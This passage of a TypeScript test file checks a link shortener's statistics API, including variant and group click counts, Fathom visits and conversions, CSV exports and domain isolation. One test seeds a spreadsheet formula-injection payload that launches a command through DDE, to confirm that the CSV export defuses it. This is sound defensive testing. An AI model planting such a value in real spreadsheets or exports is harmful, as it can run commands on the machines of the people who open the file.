      { domainId: primaryId, linkId: a1, day: T - 1, ts: dayStart(T) - 1 },
      { domainId: primaryId, linkId: a1, day: T, ts: dayStart(T) },
    ]);
    const r = await get(`/domains/${primaryId}/links/${a1}/stats?from=${d(T - 1)}&to=${d(T)}`);
    expect(r.series.map((s) => [s.date, s.clicks])).toEqual([
      [d(T - 1), 1],
      [d(T), 1],
    ]);
    expect(dayStart(T) - DAY_MS).toBe(dayStart(T - 1));
  });
});

describe("the variants of a link (Phase 4, Task 5, Q108 to Q110)", () => {
  interface Variant {
    variant: string;
    kind: "rule" | "split";
    id: string;
    name: string | null;
    destination: string | null;
    removed: boolean;
    clicks: number;
  }
  type WithVariants = Report & { variants: Variant[] };

  const TARGETING = JSON.stringify({
    rules: [
      { id: "de", countries: ["DE"], devices: [], destination: "https://example.com/de" },
      { id: "mob", countries: [], devices: ["mobile"], destination: "https://example.com/m" },
    ],
    split: [
      { id: "a", weight: 30, destination: null },
      { id: "b", weight: 70, destination: "https://example.com/b" },
    ],
  });

  beforeEach(async () => {
    await resetDb();
    owner = await setupOwner();
    primaryId = (await env.DB.prepare("SELECT id FROM domains WHERE is_primary = 1").first<number>(
      "id",
    )) as number;
    a1 = await seedLink(primaryId, "a1", "https://example.com/1");
    a2 = await seedLink(primaryId, "a2", "https://example.com/2");
    await env.DB.prepare("UPDATE links SET targeting = ? WHERE id = ?").bind(TARGETING, a1).run();
    const on = (day: number, variant: string | null, n: number, isBot = false) =>
      Array.from({ length: n }, () => ({ domainId: primaryId, linkId: a1, day, variant, isBot }));
    await addClicks([
      ...on(T - 2, "r:de", 2),
      ...on(T - 2, "s:a", 3),
      ...on(T - 2, "s:b", 1),
      ...on(T - 2, null, 4),
      // Bot clicks keep their variant, and the variants do not count them.
      ...on(T - 2, "s:a", 2, true),
      ...on(T - 1, "s:b", 2),
      // A variant and a rule that the link no longer has.
      ...on(T - 1, "s:old", 1),
      ...on(T - 1, "r:gone", 1),
      ...on(T, "s:a", 1),
      ...on(T, "s:b", 1),
      // Another link: never in the variants of a1.
      { domainId: primaryId, linkId: a2, day: T, variant: "s:a" },
    ]);
  });

  const EXPECTED: Variant[] = [
    {
      variant: "r:de",
      kind: "rule",
      id: "de",
      name: "Rule de: DE",
      destination: "https://example.com/de",
      removed: false,
      clicks: 2,
    },
    {
      variant: "r:mob",
      kind: "rule",
      id: "mob",
      name: "Rule mob: mobile",
      destination: "https://example.com/m",
      removed: false,
      clicks: 0,
    },
    {
      variant: "s:a",
      kind: "split",
      id: "a",
      name: "Variant a: 30%",
      destination: null,
      removed: false,
      clicks: 4,
    },
    {
      variant: "s:b",
      kind: "split",
      id: "b",
      name: "Variant b: 70%",
      destination: "https://example.com/b",
      removed: false,
      clicks: 4,
    },
    {
      variant: "r:gone",
      kind: "rule",
      id: "gone",
      name: null,
      destination: null,
      removed: true,
      clicks: 1,
    },
    {
      variant: "s:old",
      kind: "split",
      id: "old",
      name: null,
      destination: null,
      removed: true,
      clicks: 1,
    },
  ];

  it("counts the clicks of each rule and variant, named from the link as it is now", async () => {
    const range = `from=${d(T - 2)}&to=${d(T)}`;
    const r = await get<WithVariants>(`/domains/${primaryId}/links/${a1}/stats?${range}`);
    expect(r.variants).toEqual(EXPECTED);
    // The breakdowns are the five of Phase 2: no variant there.
    expect(Object.keys(r.breakdowns).sort()).toEqual([
      "browser",
      "country",
      "device",
      "os",
      "referrer_host",
    ]);
    // A link without targeting has none, and a link with clicks of a variant but no
    // targeting now shows them by ID.
    const other = await get<WithVariants>(`/domains/${primaryId}/links/${a2}/stats?${range}`);
    expect(other.variants).toEqual([
      {
        variant: "s:a",
        kind: "split",
        id: "a",
        name: null,
        destination: null,
        removed: true,
        clicks: 1,
      },
    ]);
    // The range limits the days: only today.
    const today = await get<WithVariants>(
      `/domains/${primaryId}/links/${a1}/stats?from=${d(T)}&to=${d(T)}`,
    );
    expect(today.variants.map((v) => [v.variant, v.clicks])).toEqual([
      ["r:de", 0],
      ["r:mob", 0],
      ["s:a", 1],
      ["s:b", 1],
    ]);
  });

  it("gives the same variants before and after the daily job rolls up the days", async () => {
    const tok = await token(primaryId, ["stats:read"]);
    const range = `from=${d(T - 2)}&to=${d(T)}`;
    const snapshot = async () => ({
      days: (await get<WithVariants>(`/domains/${primaryId}/links/${a1}/stats?${range}`)).variants,
      bots: (await get<WithVariants>(`/domains/${primaryId}/links/${a1}/stats?${range}&bots=1`))
        .variants,
      rest: (
        (await (await rest(PRIMARY, `/links/${a1}/stats?${range}`, tok)).json()) as {
          variants: Variant[];
        }
      ).variants,
      csv: await (
        await api(`/domains/${primaryId}/links/${a1}/stats.csv?report=variants&${range}`, {
          cookie: owner.cookie,
        })
      ).text(),
    });
    const before = await snapshot();
    expect(before.days).toEqual(EXPECTED);
    expect(before.bots).toEqual(EXPECTED);
    expect(before.rest).toEqual(EXPECTED);
    await rollUp();
    const rows = await env.DB.prepare(
      "SELECT COUNT(*) AS n FROM daily_dim_stats WHERE domain_id = ? AND dim = 'variant'",
    )
      .bind(primaryId)
      .first<number>("n");
    // T-2: r:de, s:a, s:b. T-1: s:b, s:old, r:gone. Today is not rolled up.
    expect(rows).toBe(6);
    expect(await snapshot()).toEqual(before);
    expect(await orphanRows()).toEqual([]);
  });

  it("exports the variants as CSV", async () => {
    const range = `from=${d(T - 2)}&to=${d(T)}`;
    const res = await api(`/domains/${primaryId}/links/${a1}/stats.csv?report=variants&${range}`, {
      cookie: owner.cookie,
    });
    expect(res.status).toBe(200);
    expect(res.headers.get("Content-Disposition")).toBe(
      `attachment; filename="links.example.com-a1-variants-${d(T - 2)}-${d(T)}.csv"`,
    );
    expect(await res.text()).toBe(
      [
        '"variant","kind","id","name","destination","clicks"',
        '"r:de","rule","de","Rule de: DE","https://example.com/de",2',
        '"r:mob","rule","mob","Rule mob: mobile","https://example.com/m",0',
        '"s:a","split","a","Variant a: 30%",,4',
        '"s:b","split","b","Variant b: 70%","https://example.com/b",4',
        '"r:gone","rule","gone",,,1',
        '"s:old","split","old",,,1',
        "",
      ].join("\r\n"),
    );
  });

  it("gives the variants of the last 24 hours from the raw clicks", async () => {
    const hourStart = Math.floor(NOW / 3_600_000) * 3_600_000;
    await addClicks([
      { domainId: primaryId, linkId: a1, day: T, ts: hourStart - 3_600_000, variant: "r:mob" },
      // 25 hours ago: not in the range.
      {
        domainId: primaryId,
        linkId: a1,
        day: T - 1,
        ts: hourStart - 24 * 3_600_000,
        variant: "r:mob",
      },
    ]);
    const r = await get<WithVariants>(`/domains/${primaryId}/links/${a1}/stats?range=24h`);
    // The clicks of today before 12:00, and the one of 11:00.
    expect(r.variants.map((v) => [v.variant, v.clicks])).toEqual([
      ["r:de", 0],
      ["r:mob", 1],
      ["s:a", 1],
      ["s:b", 1],
    ]);
  });
});

describe("the numbers of a group (Task 5, Q93)", () => {
  interface GroupLink {
    id: number;
    slug: string;
    short_url: string;
    channel: string | null;
    channel_name: string | null;
    utm_source: string | null;
    utm_medium: string | null;
    clicks: number;
  }
  interface Group {
    id: number;
    links: GroupLink[];
    total_clicks: number;
    deleted_channels: string[];
  }
  type WithGroup = Report & { group: Group | null };

  let main: number;
  let bs: number;
  let nl: number;
  let groupId: number;

  beforeEach(async () => {
    await resetDb();
    owner = await setupOwner();
    primaryId = (await env.DB.prepare("SELECT id FROM domains WHERE is_primary = 1").first<number>(
      "id",
    )) as number;
    otherId = await seedDomain({ hostname: "two.example.net" });
    a1 = await seedLink(primaryId, "a1", "https://example.com/1");
    b1 = await seedLink(otherId, "b1", "https://example.com/b");
    await seedChannels(primaryId, [
      { key: "bluesky", source: "bluesky", medium: "social", suffix: "bs" },
      { key: "newsletter", source: "newsletter", medium: "email", suffix: "nl" },
      { key: "print", source: "print", suffix: "qr" },
    ]);
    const domain = (await findDomainById(env.DB, primaryId)) as DomainRow;
    const made = await createLinks(
      env.DB,
      domain,
      {
        destination: "https://example.com/post",
        slug: "post",
        channels: ["bluesky", "newsletter", "print"],
      },
      { userId: null, source: "api" },
      { config: { d1WriteBudget: 0 } },
    );
    [main, bs, nl] = made.links.map((l) => l.link.id) as [number, number, number];
    groupId = made.links[0]?.link.group_id as number;
    // The print channel link is deleted: it is not in the group part.
    const qr = made.links[3]?.link.id as number;
    await env.DB.prepare("UPDATE links SET deleted_at = ? WHERE id = ?").bind(NOW, qr).run();
    // The channel row of the newsletter is deleted: the link keeps its key, with no name.
    await env.DB.prepare("DELETE FROM channels WHERE domain_id = ? AND key = 'newsletter'")
      .bind(primaryId)
      .run();
    const clicks = [];
    for (const day of [T - 3, T - 2, T - 1, T]) {
      clicks.push(
        { domainId: primaryId, linkId: main, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: main, day, isBot: true },
        { domainId: primaryId, linkId: bs, day, hash: hashOf(1) },
        { domainId: primaryId, linkId: bs, day, hash: hashOf(2) },
        { domainId: primaryId, linkId: qr, day, hash: hashOf(3) },
        { domainId: primaryId, linkId: a1, day, hash: hashOf(4) },
      );
    }
    clicks.push({ domainId: primaryId, linkId: nl, day: T - 2, hash: hashOf(5) });
    await addClicks(clicks);
  });

  const range = `from=${d(T - 13)}&to=${d(T)}`;

  it("gives each link its own clicks and the total, the same before and after a rollup", async () => {
    const tok = await token(primaryId, ["stats:read"]);
    const snapshot = async () => ({
      main: await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?${range}`),
      bs: await get<WithGroup>(`/domains/${primaryId}/links/${bs}/stats?${range}`),
      nl: await get<WithGroup>(`/domains/${primaryId}/links/${nl}/stats?${range}`),
      bots: await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?${range}&bots=1`),
      week: await get<WithGroup>(
        `/domains/${primaryId}/links/${bs}/stats?from=${d(T - 2)}&to=${d(T - 1)}`,
      ),
      hours: await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?range=24h`),
      rest: (await (await rest(PRIMARY, `/links/${bs}/stats?${range}`, tok)).json()) as WithGroup,
    });
    const before = await snapshot();
    const group = before.main.group as Group;
    expect(group.id).toBe(groupId);
    expect(group.links).toEqual([
      {
        id: main,
        slug: "post",
        short_url: `${PRIMARY}/post`,
        channel: null,
        channel_name: null,
        utm_source: null,
        utm_medium: null,
        clicks: 4,
      },
      {
        id: bs,
        slug: "post-bs",
        short_url: `${PRIMARY}/post-bs`,
        channel: "bluesky",
        channel_name: "bluesky",
        utm_source: "bluesky",
        utm_medium: "social",
        clicks: 8,
      },
      {
        id: nl,
        slug: "post-nl",
        short_url: `${PRIMARY}/post-nl`,
        channel: "newsletter",
        channel_name: null,
        utm_source: "newsletter",
        utm_medium: "email",
        clicks: 1,
      },
    ]);
    expect(group.total_clicks).toBe(13);
    // Each link keeps its own numbers: the main link does not add its channel links (Q93).
    expect(before.main.totals.clicks).toBe(4);
    expect(before.bs.totals.clicks).toBe(8);
    for (const [id, r] of [
      [main, before.main],
      [bs, before.bs],
      [nl, before.nl],
    ] as const) {
      expect(group.links.find((l) => l.id === id)?.clicks).toBe(r.totals.clicks);
    }
    // Every link of the group shows the same group part.
    expect(before.bs.group).toEqual(group);
    expect(before.nl.group).toEqual(group);
    expect(before.rest.group).toEqual(group);
    // With bots, as the totals of the report.
    expect(before.bots.group?.links[0]?.clicks).toBe(8);
    expect(before.bots.group?.total_clicks).toBe(17);
    expect(before.bots.totals.clicks).toBe(8);
    // A shorter range, and the last 24 hours: the clicks of today (seeded at the start of
    // the day), without the bot click of the main link.
    expect(before.week.group?.links.map((l) => l.clicks)).toEqual([2, 4, 1]);
    expect(before.hours.group?.links.map((l) => l.clicks)).toEqual([1, 2, 0]);
    expect(before.hours.totals.clicks).toBe(1);

    await rollUp();
    const after = await snapshot();
    expect(after).toEqual(before);
    expect(await groupErrors()).toEqual([]);
  });

  it("names the channels whose link in the group is deleted (review finding C3)", async () => {
    // The server never makes a deleted channel link again (Q76), so "Add channel" must not
    // offer its channel.
    const first = await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?${range}`);
    // The fixture deleted the print link of the group.
    expect(first.group?.deleted_channels).toEqual(["print"]);
    await removeLink(env.DB, primaryId, nl);
    await removeLink(env.DB, primaryId, bs);
    for (const q of [range, "range=24h"]) {
      const r = await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?${q}`);
      expect(
        r.group?.links.map((l) => l.id),
        q,
      ).toEqual([main]);
      expect(r.group?.deleted_channels, q).toEqual(["bluesky", "newsletter", "print"]);
    }
    const tok = await token(primaryId, ["stats:read"]);
    const body = (await (await rest(PRIMARY, `/links/${main}/stats`, tok)).json()) as WithGroup;
    expect(body.group?.deleted_channels).toEqual(["bluesky", "newsletter", "print"]);
    // A deleted channel link of a group of domain B is not named on domain A.
    await env.DB.batch([
      env.DB.prepare(
        "UPDATE links SET group_id = ?, channel = 'mastodon', deleted_at = 1 WHERE id = ?",
      ).bind(groupId, b1),
    ]);
    const again = await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats?${range}`);
    expect(again.group?.deleted_channels).toEqual(["bluesky", "newsletter", "print"]);
  });

  it("has no group part for a link without a group", async () => {
    const r = await get<WithGroup>(`/domains/${primaryId}/links/${a1}/stats?${range}`);
    expect(r.group).toBeNull();
    const hours = await get<WithGroup>(`/domains/${primaryId}/links/${a1}/stats?range=24h`);
    expect(hours.group).toBeNull();
    const tok = await token(primaryId, ["stats:read"]);
    const body = (await (await rest(PRIMARY, `/links/${a1}/stats`, tok)).json()) as WithGroup;
    expect(body.group).toBeNull();
  });

  it("never shows a group of domain A on domain B", async () => {
    // A link of domain B with the group ID of domain A (a row that no writer makes): its
    // report reads only links of domain B.
    await env.DB.prepare("UPDATE links SET group_id = ? WHERE id = ?").bind(groupId, b1).run();
    await addClicks([{ domainId: otherId, linkId: b1, day: T }]);
    const r = await get<WithGroup>(`/domains/${otherId}/links/${b1}/stats`);
    expect(r.group?.links.map((l) => l.id)).toEqual([b1]);
    expect(r.group?.total_clicks).toBe(1);
    const tokB = await token(otherId, ["stats:read"]);
    const body = (await (await rest(TWO, `/links/${b1}/stats`, tokB)).json()) as WithGroup;
    expect(body.group?.links.map((l) => l.id)).toEqual([b1]);
    // A link of domain A is not found through domain B.
    expect(
      (await api(`/domains/${otherId}/links/${main}/stats`, { cookie: owner.cookie })).status,
    ).toBe(404);
    expect((await rest(TWO, `/links/${main}/stats`, tokB)).status).toBe(404);
    const main_ = await get<WithGroup>(`/domains/${primaryId}/links/${main}/stats`);
    expect(main_.group?.links.map((l) => l.id)).not.toContain(b1);
  });
});

describe("the Fathom numbers (Phase 4, Task 12, Q118, Q120)", () => {
  interface Fathom {
    event: string | null;
    through: string | null;
    code: string | null;
    from: string | null;
    to: string | null;
    days: number;
    clicks: number;
    visits: number;
    conversions: number;
    campaign?: string | null;
    source?: string | null;
    group?: boolean;
    by_source?: { source: string; visits: number; conversions: number }[];
  }
  type WithFathom = Report & { fathom: Fathom | null };

  let camp: number;
  let src: number;
  let none: number;
  let main: number;
  let bs: number;
  let otherCamp: number;

  /** Fathom rows: [domain, day, campaign, source, visits, conversions]. */
  async function fathomRows(rows: [number, number, string, string, number, number][]) {
    await env.DB.batch(
      rows.map((r) =>
        env.DB.prepare(
          `INSERT INTO fathom_daily (domain_id, day, campaign, source, visits, conversions)
           VALUES (?, ?, ?, ?, ?, ?)`,
        ).bind(...r),
      ),
    );
  }

  async function setFathom(domainId: number, site: string | null, event: string | null) {
    await env.DB.prepare("UPDATE domains SET fathom_site_id = ?, fathom_event = ? WHERE id = ?")
      .bind(site, event, domainId)
      .run();
  }

  async function setState(domainId: number, from: number, day: number) {
    await env.DB.prepare(
      `INSERT INTO settings (domain_id, key, value) VALUES (?, 'fathom_state', ?)
       ON CONFLICT (domain_id, key) DO UPDATE SET value = excluded.value`,
    )
      .bind(domainId, JSON.stringify({ day, from, code: "ok", at: NOW - 3_600_000 }))
      .run();
  }

  beforeEach(async () => {
    await resetDb();
    owner = await setupOwner();
    primaryId = (await env.DB.prepare("SELECT id FROM domains WHERE is_primary = 1").first<number>(
      "id",
    )) as number;
    otherId = await seedDomain({ hostname: "two.example.net" });
    await setFathom(primaryId, "CDBUGS", "Newsletter signup");
    camp = await seedLink(primaryId, "camp", "https://example.com/c", { utm_campaign: "spring" });
    src = await seedLink(primaryId, "src", "https://example.com/s", {
      utm_campaign: "spring",
      utm_source: "news",
    });
    none = await seedLink(primaryId, "none", "https://example.com/n");
    otherCamp = await seedLink(otherId, "oc", "https://example.com/o", { utm_campaign: "spring" });
    await seedChannels(primaryId, [
      { key: "bluesky", source: "bluesky", medium: "social", suffix: "bs" },
      { key: "newsletter", source: "newsletter", medium: "email", suffix: "nl" },
    ]);
    const domain = (await findDomainById(env.DB, primaryId)) as DomainRow;
    const made = await createLinks(
      env.DB,
      domain,
      {
        destination: "https://example.com/post",
        slug: "post",
        utm: { campaign: "launch" },
        channels: ["bluesky", "newsletter"],
      },
      { userId: null, source: "api" },
      { config: { d1WriteBudget: 0 } },
    );
    [main, bs] = made.links.map((l) => l.link.id) as [number, number];
    const nl = made.links[2]?.link.id as number;

    // Clicks on every day from T - 6 to today, one bot click each day too.
    const clicks = [];
    for (let day = T - 6; day <= T; day++) {
      clicks.push(
        { domainId: primaryId, linkId: camp, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: camp, day, isBot: true },
        { domainId: primaryId, linkId: src, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: src, day, hash: hashOf(day + 100) },
        { domainId: primaryId, linkId: main, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: bs, day, hash: hashOf(day) },
        { domainId: primaryId, linkId: bs, day, hash: hashOf(day + 1) },
        { domainId: primaryId, linkId: nl, day, hash: hashOf(day) },
        { domainId: otherId, linkId: otherCamp, day, hash: hashOf(day) },
      );
    }
    await addClicks(clicks);
    // Fathom rows from T - 5 to T - 1. Only T - 4 to T - 2 are in the stored range.
    const rows: [number, number, string, string, number, number][] = [];
    for (let day = T - 5; day <= T - 1; day++) {
      rows.push(
        [primaryId, day, "spring", "", 1, 0],
        [primaryId, day, "spring", "news", 10, 2],
        [primaryId, day, "spring", "(other)", 100, 20],
        [primaryId, day, "launch", "", 3, 1],
        [primaryId, day, "launch", "bluesky", 30, 3],
        [primaryId, day, "launch", "newsletter", 300, 30],
        [otherId, day, "spring", "", 5000, 500],
      );
    }
    await fathomRows(rows);
    await setState(primaryId, T - 4, T - 2);
    await setState(otherId, T - 5, T - 1);
  });

  const range = `from=${d(T - 13)}&to=${d(T)}`;
  const linkStats = (id: number, q = range) =>
    get<WithFathom>(`/domains/${primaryId}/links/${id}/stats?${q}`);

  it("matches a link by campaign, on the stored days of the range only", async () => {
    const r = await linkStats(camp);
    expect(r.fathom).toEqual({
      event: "Newsletter signup",
      through: d(T - 2),
      code: "ok",
      from: d(T - 4),
      to: d(T - 2),
      days: 3,
      // One live click a day on T - 4 to T - 2. The bot clicks and the other days do not count.
      clicks: 3,
      // Every source of the campaign, the (other) row too, on the same three days.
      visits: 3 * 111,
      conversions: 3 * 22,
      campaign: "spring",
      source: null,
      group: false,
      by_source: [],
    });
    // The clicks do not change with bots=1: a bot click is never a visit.
    expect((await linkStats(camp, `${range}&bots=1`)).fathom?.clicks).toBe(3);
  });

  it("matches a link with a source by campaign and source", async () => {
    const r = await linkStats(src);
    expect(r.fathom).toMatchObject({
      campaign: "spring",
      source: "news",
      clicks: 6,
      visits: 30,
      conversions: 6,
    });
  });

  it("has no numbers for a link without a campaign", async () => {
    const r = await linkStats(none);
    expect(r.fathom).toMatchObject({
      campaign: null,
      from: null,
      to: null,
      days: 0,
      clicks: 0,
      visits: 0,
      conversions: 0,
      through: d(T - 2),
    });
  });

  it("uses the clicks of the group and every source of the campaign for a main link", async () => {
    const r = await linkStats(main);
    // Main 1 + bluesky 2 + newsletter 1 = 4 clicks a day, 3 days.
    expect(r.fathom).toMatchObject({
      campaign: "launch",
      source: null,
      group: true,
      clicks: 12,
      visits: 3 * 333,
      conversions: 3 * 34,
    });
    expect(r.fathom?.by_source).toEqual([
      { source: "", visits: 9, conversions: 3 },
      { source: "bluesky", visits: 90, conversions: 9 },
      { source: "newsletter", visits: 900, conversions: 90 },
    ]);
    // A channel link: its own clicks and its own source.
    const channel = await linkStats(bs);
    expect(channel.fathom).toMatchObject({
      source: "bluesky",
      group: false,
      clicks: 6,
      visits: 90,
      conversions: 9,
    });
    expect(channel.fathom?.by_source).toHaveLength(3);
    // The same numbers after the daily job rolls up the days.
    await rollUp();
    expect((await linkStats(main)).fathom).toEqual(r.fathom);
    expect((await linkStats(camp)).fathom?.clicks).toBe(3);
  });

  it("gives the domain totals on the stored days, without the rows of another domain", async () => {
    const r = await get<WithFathom>(`/domains/${primaryId}/stats?${range}`);
    expect(r.fathom).toEqual({
      event: "Newsletter signup",
      through: d(T - 2),
      code: "ok",
      from: d(T - 4),
      to: d(T - 2),
      days: 3,
      // 7 live clicks a day on the domain (camp 1, src 2, main 1, bluesky 2, newsletter 1).
      clicks: 21,
      visits: 3 * 444,
      conversions: 3 * 56,
    });
    // Domain B has the same campaign and its own rows, and no site: no numbers at all.
    const b = await get<WithFathom>(`/domains/${otherId}/stats?${range}`);
    expect(b.fathom).toBeNull();
    const bLink = await get<WithFathom>(`/domains/${otherId}/links/${otherCamp}/stats?${range}`);
    expect(bLink.fathom).toBeNull();
    // With a site, B sees its own rows only.
    await setFathom(otherId, "OTHER", null);
    const b2 = await get<WithFathom>(`/domains/${otherId}/links/${otherCamp}/stats?${range}`);
    expect(b2.fathom).toMatchObject({ visits: 5 * 5000, conversions: 5 * 500, event: null });
    expect((await linkStats(camp)).fathom?.visits).toBe(3 * 111);
  });

  it("has no Fathom numbers for the last 24 hours, and none before the first read", async () => {
    expect((await linkStats(camp, "range=24h")).fathom).toBeNull();
    await env.DB.prepare("DELETE FROM settings WHERE key = 'fathom_state' AND domain_id = ?")
      .bind(primaryId)
      .run();
    expect((await linkStats(camp)).fathom).toMatchObject({
      through: null,
      code: null,
      days: 0,
      clicks: 0,
      visits: 0,
    });
  });

  it("is in the REST API for a token of the domain", async () => {
    const tok = await token(primaryId, ["stats:read"]);
    const one = await rest(PRIMARY, `/links/${camp}/stats?${range}`, tok);
    expect(one.status).toBe(200);
    expect(((await one.json()) as WithFathom).fathom).toMatchObject({ visits: 333, clicks: 3 });
    const all = await rest(PRIMARY, `/stats?${range}`, tok);
    expect(((await all.json()) as WithFathom).fathom).toMatchObject({
      visits: 3 * 444,
      conversions: 3 * 56,
      through: d(T - 2),
    });
    // A token of another domain gets 403 (spec section 17).
    const tokB = await token(otherId, ["stats:read"]);
    expect((await rest(PRIMARY, `/links/${camp}/stats`, tokB)).status).toBe(403);
  });

  it("exports the Fathom numbers of a link as CSV with the formula guard", async () => {
    await fathomRows([[primaryId, T - 3, "spring", "=cmd|' /c calc'!A0", 7, 1]]);
    const res = await api(`/domains/${primaryId}/links/${camp}/stats.csv?report=fathom&${range}`, {
      cookie: owner.cookie,
    });
    expect(res.status).toBe(200);
    expect(res.headers.get("Content-Disposition")).toBe(
      `attachment; filename="links.example.com-camp-fathom-${d(T - 13)}-${d(T)}.csv"`,
    );
    const text = await res.text();
    const lines = text.split("\r\n");
    expect(lines[0]).toBe('"date","source","visits","conversions"');
    expect(lines.slice(1, 5)).toEqual([
      `"${d(T - 4)}","",1,0`,
      `"${d(T - 4)}","(other)",100,20`,
      `"${d(T - 4)}","news",10,2`,
      `"${d(T - 3)}","",1,0`,
    ]);
    expect(text).toContain(`"${d(T - 3)}","'=cmd|' /c calc'!A0",7,1\r\n`);
    expect(text).not.toContain(d(T - 5));
    expect(text).not.toContain(d(T - 1));
    // The link with a source: only its rows.
    const own = await (
      await api(`/domains/${primaryId}/links/${src}/stats.csv?report=fathom&${range}`, {
        cookie: owner.cookie,
      })
    ).text();
    expect(own.split("\r\n").filter(Boolean)).toHaveLength(4);
    // A domain without a site: 404.
    const none_ = await api(
      `/domains/${otherId}/links/${otherCamp}/stats.csv?report=fathom&${range}`,
      { cookie: owner.cookie },
    );
    expect(none_.status).toBe(404);
  });

  it("gives every member the numbers, and the owner the state of each domain", async () => {
    const viewer = await memberSession("v@example.com", { [primaryId]: "viewer" });
    const r = await get<WithFathom>(`/domains/${primaryId}/stats?${range}`, viewer.cookie);
    expect(r.fathom?.visits).toBe(3 * 444);
    const list = await get<{
      domains: { id: number; fathomState?: unknown; fathomSiteId: unknown }[];
    }>("/domains");
    expect(list.domains.find((x) => x.id === primaryId)).toMatchObject({
      fathomSiteId: "CDBUGS",
      fathomState: {
        through: d(T - 2),
        from: d(T - 4),
        code: "ok",
        at: new Date(NOW - 3_600_000).toISOString(),
      },
    });
    const forViewer = await get<{ domains: { id: number; fathomState?: unknown }[] }>(
      "/domains",
      viewer.cookie,
    );
    expect(forViewer.domains[0]?.fathomState).toBeUndefined();
  });
});
